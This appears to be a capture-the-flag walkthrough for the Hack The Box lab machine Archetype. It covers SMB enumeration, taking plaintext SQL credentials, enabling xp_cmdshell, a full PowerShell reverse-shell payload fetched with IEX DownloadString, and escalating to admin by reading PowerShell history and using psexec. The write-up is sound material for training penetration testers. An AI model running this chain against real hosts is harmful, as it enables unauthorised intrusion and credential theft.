
Pre-Reqs:
VPN pack downloaded
VM environment download

***

To get started download your connection pack and make sure you have all the pre-reqs!

## Step 1: Enumeration

We are going to enumerate the ip address using nmap to see what services we are dealing with.

Start by using the command: `nmap -sC -sV 10.10.10.27`

you should see 4 services being hosted on the ip.

<img width="346" alt="chrome_4iYU1RGb9l" src="https://user-images.githubusercontent.com/36571775/107594512-0b380880-6be0-11eb-9f06-73b326dc7e9c.png">

We can see that ports 445 and 1433 are open which are associated with file sharing (smb) and a SQL server

## Step 2: Accessing the SMB server

We can use a smb client to connect to the server and see if there are any accessible shares. These are often used to store configuration files with passwords and other nice information.

We will use the following command to get a list of the shares:

`smbclient -N -L \\\\10.10.10.27\\`

We will see a couple shares come up.

<img width="187" alt="chrome_Qd2cUsgsRC" src="https://user-images.githubusercontent.com/36571775/107594425-e2b00e80-6bdf-11eb-954c-a226e6f15ee6.png">

Lets access the backup by typing: `smbclient -N -L \\\\10.10.10.27\\backups`

A file named prod.dtsConfig is present lets try and access it

to download it use the command: get prod.dtsConfig

within this file we get some nice passwords and a user account in plain text

**SAVE THE PASSWORD**

***

## Step 3: Foothold

We see that the file from before holds We see that it contains a SQL connection string, containing credentials for the local Windows user **ARCHETYPE\sql_svc.**

Now we are going to try and connect to the sql server using a special program called mssqlclient.py by Impacket

### to download the file we are going clone the repository

`git clone https://github.com/SecureAuthCorp/impacket.git`

once downloaded you **have to** cd into **impacket/examples**

## Connecting to the SQL Server

use the command mssqlclient.py ARCHETYPE/sql_svc@10.10.10.27

It will ask you for a password, input what you found before.

We can use the **IS_SRVROLEMEMBER ** function to reveal whether the current SQL user has sysadmin (highest level) privileges on the SQL Server. This is successful, and we do indeed have sysadmin privileges.

This will allow us to enable xp_cmdshell and gain Remote Code Execution RCE on the host. Let's attempt this, by inputting the commands below.

`EXEC sp_configure 'Show Advanced Options', 1;`

`reconfigure;`

`sp_configure;`

`EXEC sp_configure 'xp_cmdshell', 1`

`reconfigure;`

`xp_cmdshell "whoami"`

## Step 4: Reverse Shell Time

We need to create our payload for the shell that we will plant on the server through the SQL server.

lets create a file called shell.ps1 (you can do `touch shell.ps1` then edit it)

in the file type:

`$client = New-Object System.Net.Sockets.TCPClient("10.10.14.3",443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "# ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`
 
However, it is important to change the ip in the beginning with your current vpn ip. (ifconfig and look for a tun adapter)

Next, stand up a mini webserver in order to host the file. We can use Python.

`python3 -m http.server 80`

Next we have to install ufw on our machine as newer versions of kali don't have all tools installed from the beginning

`sudo apt-get install ufw`

Next setup a netcat listener on port 443 and use ufw to allow callbacks on port 80 and 443 to our machine 

`nc -lvnp 443`

`ufw allow from 10.10.10.27 proto tcp to any port 80,443`

### Executing the shell

In our SQL terminal we are going to tell it to download the ps1 file from our machine through our mini web server and put it on the target machine.

Use the following command and if everything goes right, you should get a connection in your netcat terminal. 

**make sure to use your specified ip**

`xp_cmdshell "powershell "IEX (New-Object Net.WebClient).DownloadString(\"http://10.10.14.x/shell.ps1\");"`

## Step 5: Privilege Escalation

In terminal use the command to see who was recenetly logged in and their user and password:

`type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt` 

Lastly, we are going to use another tool called **psexec.py** thats found in the impacket/examples

use the login info we just obtained to get into the windows system

`psexec.py administrator@10.10.10.27`

input the password and you're in!

now just cd to the desktop and read the flag!

use dir, type, and cd to navigate

## Input the flag here under: Archetype

https://www.hackthebox.eu/home/start
